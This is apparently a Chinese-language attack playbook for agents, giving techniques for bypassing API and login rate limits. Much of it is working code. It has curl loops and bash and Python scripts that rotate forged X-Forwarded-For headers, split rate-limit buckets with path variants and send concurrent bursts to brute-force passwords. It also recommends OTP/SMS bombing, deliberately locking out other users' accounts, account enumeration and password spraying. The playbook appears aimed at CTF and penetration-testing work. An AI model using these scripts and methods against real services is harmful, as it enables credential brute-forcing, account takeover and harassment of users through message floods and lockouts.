---
title: API 与登录限流绕过
categories: ["web"]
topics: ["限流绕过", "X-Forwarded-For", "OTP 轰炸", "并发突刺", "账号枚举"]
signals: ["rate limit", "429", "X-Forwarded-For", "captcha", "otp"]
load_when: 遇到 429/Too Many Requests、验证码、账号锁定或需要暴力爆破凭证时
---

# API 与登录限流绕过

> **适用版本**：通用反向代理（Nginx/HAProxy/Cloudflare/AWS ALB）+ 应用层限流（Redis 计数器、Django Ratelimit、Spring Bucket4j、express-rate-limit）
> **最后更新**：2026-12-06
> **覆盖**：IP 伪造头、路径规范化差异、参数污染、并发与时序绕过、验证码/OTP 轰炸、账号锁定与枚举
> **参考**：OWASP Automated Threats OAT-008/OAT-009、CWE-307、PortSwigger 认证相关章节

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：响应头 `X-RateLimit-Limit/Remaining/Reset`、`Retry-After`、`RateLimit-*`（RFC 9331 draft），或直接 429/503；也可能是「第 6 次起返回固定文案」的软限流（HTTP 200 + 通用错误消息），需用响应长度对比识别。

5 分钟命令清单：

```bash
# 0. 指纹：限流发生在哪一层
curl -si https://t/login -X POST -d 'u=a&p=b' | grep -iE 'server|x-ratelimit|retry-after|cf-ray|via|x-cache'
# 1. 基线：确定阈值与窗口
for i in $(seq 1 15); do curl -s -o /dev/null -w "$i %{http_code}\n" https://t/login -X POST -d 'u=admin&p=x'; sleep 1; done
# 2. IP 头伪造
for h in 'X-Forwarded-For: 1.1.1.1' 'X-Real-IP: 1.1.1.1' 'X-Originating-IP: 1.1.1.1' 'Client-IP: 1.1.1.1' 'X-Client-IP: 1.1.1.1' 'True-Client-IP: 1.1.1.1' 'Forwarded: for=1.1.1.1'; do
  printf '%-28s' "$h"; curl -s -o /dev/null -w '%{http_code}\n' https://t/login -X POST -H "$h" -d 'u=admin&p=x'; done
# 3. 路径变换（同一 handler，不同 key）
for p in /login /login/ /Login /LOGIN /login/. /login// /%6cogin /login?x=1 /api/../login; do
  printf '%-16s' "$p"; curl -s -o /dev/null -w '%{http_code}\n' "https://t$p" -X POST -d 'u=admin&p=x'; done
# 4. 参数污染与重复
curl -s -o /dev/null -w '%{http_code}\n' https://t/login -X POST -d 'u=admin&u=admin&p=x'
# 5. 并发突刺（看是否 pass-through 窗口）
seq 1 50 | xargs -P 50 -I{} curl -s -o /dev/null -w '%{http_code}\n' https://t/login -X POST -d 'u=admin&p=x{}' | sort | uniq -c
```

| 现象 | 推断 |
| --- | --- |
| 换 `X-Forwarded-For` 后剩余次数重置 | 限流键取自该头，且未做可信代理裁剪（已验证路径） |
| 429 的 body 与 503 不同 | 应用层与网关层双限流，需分别绕过 |
| 加尾斜杠后 404 而非 429 | 路径是 key 的一部分，用规范化差异分裂桶 |
| 并发 50 个请求只有 5 个 429 | 计数非原子（read-modify-write），存在突刺窗口 |
| 第 N 次后返回 200 但文案固定 | 软限流，需按响应长度或关键字判定，别只看状态码 |
| 验证码只在第 6 次出现 | 触发式验证码，前 5 次可用于枚举 |
| 锁定提示「账号已锁定」 | 存在账号维度锁定，测他人账号触发可得枚举侧信道 |

## 核心知识点

### 1. 限流键（bucket key）决定一切
常见键组合：`ip`、`ip+route`、`ip+username`、`username`、`session`、`token`、`bodyhash`。绕过本质是让「服务端计算的键」与「实际业务主体」偏离。判断顺序：先测单 IP 重复请求（确认阈值），再逐维变换（IP 头、路径、大小写、参数、cookie、UA），看哪一维重置计数。

### 2. 代理信任链与 IP 伪造
`X-Forwarded-For` 是逗号列表，多数框架取**第一个**（最左）或**最后一个**（最右，可信代理追加）。测试应同时试：单值、双值（`1.1.1.1, 2.2.2.2`）、以及 `X-Forwarded-For: 127.0.0.1`（可触发「内网免限流」白名单逻辑）。云厂商特征头：Cloudflare `CF-Connecting-IP`、AWS ALB `X-Forwarded-For` 追加、Azure `X-Azure-ClientIP`。注意：有些实现只在请求**缺少**该头时才用 socket IP，此时伪造无效——这是常见误判点，必须用「剩余次数是否回升」而非「响应是否 200」来验证。

### 3. 路径与请求规范化差异
限流中间件在路由解析**前**按原始 URI 取键，而业务在**后**按规范化路由执行。可利用差异：`/api/login` vs `/api/login/` vs `/API/Login`（大小写不敏感框架）vs `/api//login` vs `/api/login%00` vs `/api/login;.css`（Tomcat 矩阵参数）vs `/api/login?`。反向代理与应用路由规范化不一致时（Nginx `merge_slashes` 默认 on），`//` 会被折叠，但若限流在应用层则以原始串为键。

### 4. 计数原子性与并发突刺
Redis `INCR`+`EXPIRE` 若分两步，存在无 TTL 的永久桶或竞态；应用层「先读后写」在并发下会漏计。突刺手法：一次性并发 N 个请求（N 远大于阈值），实际通过量常为 `阈值 + 并发窗口内漏计`。HTTP/2 单连接多路复用把 N 个请求压进同一 TCP，规避按连接限流，也让「同源」判定更宽松。HTTP/1.1 下用 `Connection: keep-alive` + pipelining 类似效果但受服务器支持限制。

### 5. 验证码与 OTP 的四类缺陷
① **可复用**：同一 captcha token 通过多次校验（校验后未失效）；② **可预测**：4~6 位数字、无尝试次数限制（对应爆破 `000000-999999` 需限流绕过配合）；③ **绑定错位**：captcha 绑定 session 但 OTP 校验只认手机号，跨 session 复用；④ **旁路**：响应体泄漏答案（`data-captcha-answer`）、OCR 可解、或 `captcha=off`、`X-Skip-Captcha: 1` 后门。OTP 轰炸价值在于「耗尽受害者配额/触发风控锁定」，或利用「OTP 错误次数与正确次数共用计数器」实现 DoS 后接管。

### 6. 账号锁定与枚举
锁定策略分三类：硬锁定（N 次失败锁 15 分钟，可被用于 DoS 他人账号）、软锁定（仅延迟响应）、无锁定但有全局限流。枚举侧信道：`Invalid password` vs `No such user`、响应时间差（bcrypt 只在用户存在时执行）、锁定提示差异、注册接口 `Email already registered`。绕过：邮箱大小写/加点（`A@x.com`、`a+1@x.com` 常被应用视为同一账号但计数字符串不同）、Unicode 归一化、`username` 前后空格。

## 攻击链与解题流程

### Step 1 建立阈值与窗口基线
**目的**：确定「多少请求触发、多久恢复」，后面所有绕过都要与此对照。
**命令**：`for i in $(seq 1 20); do curl -s -o /dev/null -w "%{http_code}\n" ...; done | uniq -c`，并在首个 429 后 `sleep 30/60` 各重测一次判断窗口。
**前提**：有稳定可重复的失败请求（错密码）。
**失败分支**：立刻 429 且 60s 不恢复 → 可能是 WAF 而非应用限流，转测 WAF 绕过（编码、分块传输）。

### Step 2 判定限流层级与键
**目的**：知道改什么维度能重置。
**命令**：Step 0 的 header 指纹；再逐维单变量测试（只改一个维度，其他不变），记录 `X-RateLimit-Remaining` 或第几次触发 429。
**前提**：响应暴露剩余次数（没有则用触发序号推断）。
**失败分支**：全维度无效 → 键可能是 `session cookie`，尝试丢弃 cookie（服务端按匿名 IP 限流）或换新 session 逐个消耗。

### Step 3 IP 头伪造与可信代理探测
**目的**：把请求伪装成不同来源 IP。
**命令**：遍历 7 个常见头，每个头用不同 IP（`1.1.1.1`、`8.8.8.8`、`127.0.0.1`、`10.0.0.1`、`::1`），观察是否重置。
**前提**：限流层直接信任头值。
**失败分支**：全部无效 → 尝试双重头（`X-Forwarded-For: 1.1.1.1` + `X-Real-IP: 2.2.2.2`）、大小写变体（`x-forwarded-for`、`X-Forwarded-For ` 带空格）、`Forwarded: for="[::1]"`；仍失败则走 IPv6 地址轮换（若目标支持且你有 /64）。

### Step 4 路径/参数分化与并发突刺
**目的**：用规范化差异分裂计数桶，或用并发窗口超发。
**命令**：路径变体表 + `xargs -P` 突刺；突刺时统计「成功次数」而非「429 次数」。
**前提**：限流 key 含原始 URI；或计数非原子。
**失败分支**：路径变体全 429 → 说明按 handler 归一化计数；突刺无效 → 计数用 Lua 脚本原子化，转 Step 5。

### Step 5 验证码/OTP 与账号维度绕过
**目的**：在有限请求内完成爆破或枚举。
**命令**：先测 captcha token 复用（同 token 连续提交 3 次）、OTP 重放（同一 OTP 用两次）、邮箱变体（`admin@x.com` / `Admin@x.com` / `admin+1@x.com`）、以及锁定计数器是否与 IP 绑定（换 IP 头后失败次数是否清零）。
**前提**：存在多因素环节。
**失败分支**：OTP 严格一次性 → 转攻「发送接口」本身（短信轰炸、邮件轰炸）或找 OTP 校验的时序侧信道（逐位比较提前返回）。

## 常见变体与绕过

- **头名变体**：`X-Forwarded-For`、`X-Forwarded-Host`、`X-Real-IP`、`X-Client-IP`、`X-Originating-IP`、`X-Remote-IP`、`X-Remote-Addr`、`Client-IP`、`True-Client-IP`、`CF-Connecting-IP`、`Fastly-Client-IP`、`Forwarded`。
- **值变体**：`127.0.0.1`（内网白名单）、`::1`、`0.0.0.0`、`localhost`、私有段 `10.0.0.1`、CIDR 误判 `1.1.1.1/8`、超长列表 `a, b, c`。
- **方法/协议差异**：`GET` 与 `POST` 共用桶？`OPTIONS` 是否计数？HTTP/2 多路复用 vs HTTP/1.1 pipelining；`Transfer-Encoding: chunked` 分块慢速发送。
- **内容维度**：`Content-Type` 从 JSON 换 form；body 加无意义填充改变 bodyhash；JSON 键顺序变化；`Content-Encoding: gzip`。
- **凭据维度**：每请求换 `Authorization`、换 `Cookie` 会话（服务端为匿名会话单独建桶）。
- **参数污染**：`u=admin&u=other`（校验取前者、业务取后者）、`?a=1&a=2`、`__proto__`/`constructor` 注入影响计数逻辑（Node 场景）。
- **Unicode/编码**：`%2e`、`%2f`、`%00`、全角字符、`/login` 与 `/log%69n`、双重编码 `%252f`。
- **时间维度**：窗口边界对齐（在窗口切换瞬间双发）、固定窗口 vs 滑动窗口差异、`Retry-After` 到期瞬间突刺。
- **验证码绕过**：答案回显、OCR、复用 token、`captcha` 参数置空/删除、旧 token 重放、服务端仅校验长度。
- **OTP 绕过**：万能码（`000000`/`123456` 在测试环境常被硬编码）、响应体含 `debug_code`、`/api/otp/verify?code=` 与 `/verify` 双端点策略不同、错误次数重置接口。

## 工具与脚本模板

### 依赖与版本
| 工具 | 版本 | 用途 |
| --- | --- | --- |
| curl | ≥ 7.86 | 手工验证 |
| ffuf | ≥ 2.1.0 | 路径变体与密码字典 |
| httpx (Python) | ≥ 0.27 | HTTP/2 并发 |
| asyncio + aiohttp | ≥ 3.9 | 高并发突刺 |
| Burp Intruder / Turbo Intruder | ≥ 2024.x | 单包多请求（gate 技术） |
| h2load | ≥ 1.60 | HTTP/2 多路复用压测 |
| sqlmap `--delay`/`--threads` | ≥ 1.8 | 参考其限流退避策略 |

### 模板 1：IP 头循环 + 阈值探测（bash）
```bash
#!/usr/bin/env bash
# 目标：找到能重置计数的头；每轮换 IP，记录首次 429 的序号
TARGET="$1"; BODY="u=admin&p=wrong"
for H in X-Forwarded-For X-Real-IP X-Client-IP X-Originating-IP True-Client-IP CF-Connecting-IP Forwarded; do
  ok=0
  for i in $(seq 1 25); do
    code=$(curl -s -o /dev/null -w '%{http_code}' -X POST "$TARGET" \
      -H "$H: 10.9.$((RANDOM%250)).$((RANDOM%250))" -d "$BODY")
    [ "$code" = "429" ] && break
    ok=$((ok+1))
  done
  echo "$H -> passes=$ok"
done
```

### 模板 2：asyncio 突刺（共用连接，验证非原子计数）
```python
#!/usr/bin/env python3
# 一次性发出 N 个并发请求，统计实际通过数；通过数 > 阈值 说明存在竞态窗口
import asyncio, aiohttp, sys, collections
URL, N, HDRS = sys.argv[1], int(sys.argv[2]), {}
async def one(s, i, results):
    try:
        async with s.post(URL, data={"u": "admin", "p": f"x{i}"}, headers=HDRS, timeout=10) as r:
            results.append(r.status)
    except Exception as e:
        results.append(type(e).__name__)
async def main():
    results = []
    conn = aiohttp.TCPConnector(limit=0, force_close=False, enable_cleanup_closed=True)
    async with aiohttp.ClientSession(connector=conn) as s:
        await asyncio.gather(*[one(s, i, results) for i in range(N)])
    print(collections.Counter(results))
asyncio.run(main())
```

### 模板 3：路径变体分裂桶
```bash
# 每个变体各发 5 次，若某个变体从不出现 429，即找到独立桶
BASE=https://target
for P in "/login" "/login/" "/Login" "/LOGIN" "/login/." "/login//" "/%6cogin" "//login" "/api/../login" "/login%20"; do
  codes=$(for i in 1 2 3 4 5; do curl -s -o /dev/null -w '%{http_code} ' -X POST "$BASE$P" -d 'u=a&p=b'; done)
  echo "$P => $codes"
done
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 用「200 状态」判定绕过成功 | 实际是软限流返回 200 + 错误文案 | 固定错误文案做 grep 统计，或用响应长度聚类 |
| 伪造头后看到 200 就以为成功 | 该头未被信任，仍按真实 IP 计数 | 连发阈值+1 次，看是否在第 N+1 次 429 |
| 忽略 WAF 与网关双层限流 | 应用层绕过成功但仍被云 WAF 拦截 | 检查 `Server`/`CF-Ray`，先分级再分维 |
| 突刺统计错误 | 统计 429 数量而非成功数量 | 以「成功响应数 - 阈值」为增量 |
| 认为 HTTP/2 必然绕过 | 服务器按 TCP 连接计桶，反而更易触发 | 对比 HTTP/1.1 与 h2 的触发序号 |
| 无脑爆破导致账号锁定 | 目标账号被别人锁死，赛题流程中断 | 先用不存在账号测锁定策略，再决定是否碰真实账号 |
| 邮箱变体误判 | `a+1@x.com` 在目标系统是独立账号 | 用注册接口验证变体是否归一化到同一账号 |
| 忽略 `Retry-After` 边界 | 以为是无限期封锁 | 严格等到 `Retry-After` 后单发一次，看是否恢复 |

## 进阶方向

- **限流状态机逆向**：用二分法测「T 秒内 N 次」的精确 (N,T)，构造 `N/T` 最大吞吐；滑动窗口在边界处可双倍通过。
- **Token bucket 泄漏率利用**：若桶容量 C 与补充速率 r 可知，最佳策略是「匀速 r 请求/秒」而非突刺，长期吞吐更高。
- **分布式绕过**：Tor 出口节点轮换、IPv6 /64 子网轮换、云函数出口 IP 池；注意成本与合法性边界。
- **Turbo Intruder gate 技术**：把 N 个请求在服务端同一时刻释放（last-byte sync），专治单包多请求限流。
- **验证码的 ML/OCR 经济性**：现代 text captcha 用 tesseract 预处理成功率约 30–60%（需实测），几何/滑块需图像模板匹配。
- **限流与业务组合拳**：先用限流绕过做账号枚举，再用枚举结果做定向密码喷洒（password spraying），注意触发账号锁定的概率。
- **观测指标**：自建 `p95 延迟` 与 `429 率` 曲线，识别窗口切换点；对 CTF 环境可直接从源码/config 读 `limit` 配置。

## 参考来源

1. OWASP Automated Threats to Web Applications (OAT-008 Credential Stuffing, OAT-009 CAPTCHA Defeat) — https://owasp.org/www-project-automated-threats-to-web-applications/（访问于 2026-12-06）
2. OWASP WSTG — Testing for Weak Lock Out Mechanism — https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/04-Authentication_Testing/03-Testing_for_Weak_Lock_Out_Mechanism（访问于 2026-12-06）
3. OWASP WSTG — Testing for Bypassing Authentication Schema — https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/04-Authentication_Testing/04-Testing_for_Bypassing_Authentication_Schema（访问于 2026-12-06）
4. CWE-307 Improper Restriction of Excessive Authentication Attempts — https://cwe.mitre.org/data/definitions/307.html（访问于 2026-12-06）
5. PortSwigger — Brute-force attacks / rate limits — https://portswigger.net/web-security/authentication/password-based（访问于 2026-12-06）
6. PortSwigger Research — Turbo Intruder & HTTP/2 single-packet attack — https://portswigger.net/research/http2（访问于 2026-12-06）
7. MDN — X-Forwarded-For — https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/X-Forwarded-For（访问于 2026-12-06）
8. RFC 9110 HTTP Semantics (429 Too Many Requests 相关) — https://www.rfc-editor.org/rfc/rfc9110（访问于 2026-12-06）
9. PayloadsAllTheThings — Account Takeover / Rate Limit Bypass — https://github.com/swisskyrepo/PayloadsAllTheThings（访问于 2026-12-06）
